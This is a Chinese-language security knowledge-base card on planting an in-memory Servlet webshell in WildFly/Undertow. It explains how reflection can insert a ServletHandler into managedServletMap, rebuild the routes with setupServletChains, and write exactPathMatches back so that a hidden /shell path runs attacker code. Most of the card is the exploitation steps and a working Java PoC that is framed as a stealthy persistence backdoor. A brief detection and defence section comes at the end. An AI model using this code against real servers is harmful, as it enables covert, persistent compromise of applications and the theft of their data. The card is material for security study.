---
id: web-java-component-wildfly-undertow-servlet-memshell-managedservletmap-exactpathmatches
title: WildFly(Undertow) Servlet 内存马：向 ManagedServlets.managedServletMap 塞入 ServletHandler 并重建 setupServletChains 生成的 exactPathMatches
type: scenario
domain: web
path: web/java/component
technique: wildfly-undertow-servlet-memshell-managedservletmap-exactpathmatches
tags:
- java
- wildfly
- undertow
- memshell
- servlet
- reflection
- javax-servlet
- persistence
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1164
  verified_at: '2026-12-13T14:28:09+08:00'
  notes: 已对照原文及全部36张截图核对：managedServletMap写入ServletHandler、反射调用setupServletChains重建、回写旧data.exactPathMatches、访问/shell返回this is ServletShell均与截图一致；原理中ServletDispatchingHandler分发链见原文截图；原文仅写测试环境26.1.0.Final非受影响版本，未设versions；Filter路线由既有verified卡覆盖，跳过建卡合理
url: /docs/web/java/component/web-java-component-wildfly-undertow-servlet-memshell-managedservletmap-exactpathmatches/
draft: false
kb_aliases:
- WildFly Servlet 内存马
- Undertow Servlet 内存马
- managedServletMap 注入
- ServletPathMatchesData exactPathMatches 替换
- setupServletChains 重新生成路由
- ServletInfo ServletHandler 反射注册
---

## 一句话结论

在 WildFly（Undertow Servlet 层）内拿到任意 Java 代码执行后，反射取当前请求的 `Deployment`，向 `ManagedServlets.managedServletMap`（`CopyOnWriteMap`）放入由 `new ServletInfo(name, servletClass)`（含 `addMapping`）与 `new ManagedServlet(...)`/`new ServletHandler(...)` 构造的处理器，反射调用 `ServletPathMatches.setupServletChains()` 重新生成 `ServletPathMatchesData`，再把新对象的 `exactPathMatches` 写回原 `ServletPathMatches.data`，即可注册一个响应指定路径的内存 Servlet 马，web.xml 与部署目录均无改动。

## 原理

- **Undertow 的路由分发**：请求进入 `ServletDispatchingHandler.handleRequest` 后，从 `exchange.getAttachment(ServletRequestContext.ATTACHMENT_KEY).getCurrentServlet()` 取到 `ServletChain`，调用 `info.getHandler().handleRequest(exchange)`，最终执行到 `ServletHandler` 持有的 `ManagedServlet`。
- **ServletChain 来自 ServletPathMatches.setupServletChains()**：该方法遍历 `Deployment.getServletContext()` 上下游的部署对象图，把所有 servlet 的映射收集为 path→ServletHandler，再与 Filter 映射组合，最后 `builder.build()` 返回 `ServletPathMatchesData(exactPathMatches, prefixMatches, nameMatches)`；`ServletPathMatches` 的 `data` 字段保存这个结果，后续请求按 `exactPathMatches`/`prefixMatches` 查找处理链。
- **两个可被反射改写的运行时注册表**：`ManagedServlets.managedServletMap`（`CopyOnWriteMap<String, ServletHandler>`）决定「有哪些 servlet」；`ServletPathMatchesData.exactPathMatches`（`HashMap<String, ServletPathMatch>`）决定「哪个路径命中哪个 ServletChain」。只往 map 里 put 而不重建路由，路径匹配不会变化；反之只改映射而 map 里没有处理器，重建时也找不到对应 servlet。
- **重建入口是私有方法**：`ServletPathMatches.setupServletChains()` 为 private，可通过 `getDeclaredMethod + setAccessible(true)` 调用；它读取 `managedServletMap` 的最新内容，返回全新的 `ServletPathMatchesData`，其中 `exactPathMatches` 已包含新加 servlet 的路径。
- **为什么需要回写旧 data**：请求分发走的是 `ServletPathMatches.data` 这个既有对象（其 `exactPathMatches` 在构造后通常不再变化），因此要把新 data 里的 `exactPathMatches` 通过反射写入旧 data 的同名字段（或整体替换 `ServletPathMatches.data`），新路由才立即生效；原文选择替换字段值。
- **为什么隐蔽**：`managedServletMap` 与 `exactPathMatches` 都是部署期构建好的内存对象，与磁盘部署描述符没有绑定或校验；恶意 Servlet 只存在于 JVM 堆内，随应用重启消失，但存活期间每次命中映射路径都会执行。

## 触发条件

- 目标为 WildFly（原文测试环境 JBoss/WildFly 26.1.0.Final）或其他基于 Undertow Servlet 层的容器。
- 攻击者已能在 JVM 内执行 Java 代码，且执行点位于处理 HTTP 请求的线程（需要从线程变量拿到 `ServletRequestContext`）。
- 恶意 Servlet 类可被部署的 ModuleClassLoader 加载（随注入代码部署，或先 defineClass 进该加载器），有可用无参构造器并实现 `javax.servlet.Servlet`（通常继承 `HttpServlet`）。
- 反射访问 `Thread.threadLocals` 等私有字段：JDK 8 可直接进行；JDK 9+ 需 `--add-opens java.base/java.lang=ALL-UNNAMED`。
- Servlet 名与 URL 映射未被现有部署占用。

## 利用步骤

1. **取 Deployment**：遍历 `Thread.currentThread().threadLocals.table` 中的每个 Entry，`entry.value` 类名含 `ServletRequestContext` 时，取 `currentServletContext`，再反射读 `deployment`（`DeploymentImpl`）。
2. **取注册表与旧路由**：反射 `deployment.servlets`（`ManagedServlets`），取其 `managedServletMap` 与 `servletPaths`（`ServletPathMatches`）；旧 `data`（`ServletPathMatchesData`）从 `servletPathMatches.data` 取得。
3. **构造处理器**：`Thread.currentThread().getContextClassLoader().loadClass(恶意Servlet类名)` → `new ServletInfo(name, servletClass)` 并 `addMapping("/shell")` → `new ManagedServlet(servletInfo, deployment.getServletContext())` → `new ServletHandler(managedServlet)`，放入 `managedServletMap.put(name, handler)`。
4. **重建路由**：反射调用 `ServletPathMatches.setupServletChains()`，得到新的 `ServletPathMatchesData`，取其中的 `exactPathMatches`。
5. **回写生效**：反射把新的 `exactPathMatches` 写入旧 `data.exactPathMatches` 字段。
6. **验证**：访问 `/shell`，请求经 `ServletChain → ServletHandler → 恶意 Servlet` 执行；原文以页面输出 `this is ServletShell` 作为成功标志。

## PoC

```java
// 精简骨架；getField 为沿继承链查找并 setAccessible 的工具方法
Object thread = Thread.currentThread();
Object table = getField(getField(thread, "threadLocals"), "table");
io.undertow.servlet.api.Deployment deployment = null;
for (int i = 0; i < java.lang.reflect.Array.getLength(table); i++) {
    Object entry = java.lang.reflect.Array.get(table, i);
    if (entry == null) continue;
    Object value = getField(entry, "value");
    if (value != null && value.getClass().getName().contains("ServletRequestContext")) {
        Object servletContext = getField(value, "currentServletContext");
        deployment = (io.undertow.servlet.api.Deployment) getField(servletContext, "deployment");
        break;
    }
}
Object servlets = getField(deployment, "servlets");                       // ManagedServlets
io.undertow.servlet.handlers.ServletPathMatches spm =
        (io.undertow.servlet.handlers.ServletPathMatches) getField(servlets, "servletPaths");
Object data = getField(spm, "data");                                      // ServletPathMatchesData
io.undertow.util.CopyOnWriteMap managedServletMap =
        (io.undertow.util.CopyOnWriteMap) getField(servlets, "managedServletMap");

Class<?> shell = Thread.currentThread().getContextClassLoader().loadClass("org.example.ServletInject$ServletShell");
io.undertow.servlet.api.ServletInfo info =
        new io.undertow.servlet.api.ServletInfo("ServletShell", (Class<? extends javax.servlet.Servlet>) shell);
info.addMapping("/shell");
io.undertow.servlet.core.ManagedServlet ms =
        new io.undertow.servlet.core.ManagedServlet(info, deployment.getServletContext());
managedServletMap.put("ServletShell", new io.undertow.servlet.handlers.ServletHandler(ms));

java.lang.reflect.Method m = spm.getClass().getDeclaredMethod("setupServletChains");
m.setAccessible(true);
Object rebuilt = m.invoke(spm);                                            // ServletPathMatchesData
Object newExact = getField(rebuilt, "exactPathMatches");
java.lang.reflect.Field f = data.getClass().getDeclaredField("exactPathMatches");
f.setAccessible(true);
f.set(data, newExact);                                                     // 回写旧 data
```

恶意 Servlet 的 `doGet` 中执行任意操作并写回响应（原文输出 `this is ServletShell`）。

## 变体与关联

- **同容器 Filter 路线**：`DeploymentInfo.insertFilterUrlMapping` + `deployment.getFilters().addFilter(FilterInfo)`，见 `[[web-java-component-wildfly-undertow-filter-memshell-deploymentinfo-managedfilters]]`；Filter 与 Servlet 两条链互不依赖，可配合使用。
- **对称的部署 API 路线**：也可用 `DeploymentInfo.addServlet` + `Deployment.getServlets().addServlet`（走 `ManagedServlets.addServlet` 内部触发 `servletPathMatches.invalidate()`），本卡记录的是直接写 `managedServletMap` + 手工重建 + 回写路由的路线，二者适用面相同但操作对象不同。
- **其他容器 Servlet 内存马对照**：Tomcat 通过 `StandardContext` 的 wrapper 注册表动态注册 Servlet（`[[web-java-component-tomcat-standardcontext-servlet-memshell]]`）；各容器都需要同时更新「实例/定义注册表」与「路径映射」，只是字段与重建/失效方式不同。
- **入口来源**：通常接在反序列化、表达式注入或文件上传等代码执行入口之后，作为持久化/免杀后门；重启应用后失效，需重新注入。

## 检测与防御

- 检测：内存马排查工具遍历 `ManagedServlets.managedServletMap`、`ServletPathMatches.data.exactPathMatches`，与 web.xml/注解声明比对，出现无部署来源的 servlet 名/映射即告警；运行期出现无对应 class 文件的 Servlet 实现类；访问日志中出现无法解释的新路径与响应特征。
- 防御：修补导致任意代码执行的入口，阻止任意字节码加载；RASP 监控对 `setupServletChains`、`managedServletMap.put`、`exactPathMatches` 字段的反射访问与 `Field.setAccessible`；应用侧最小权限并定期重启；发现注入后重启进程并轮换凭据。
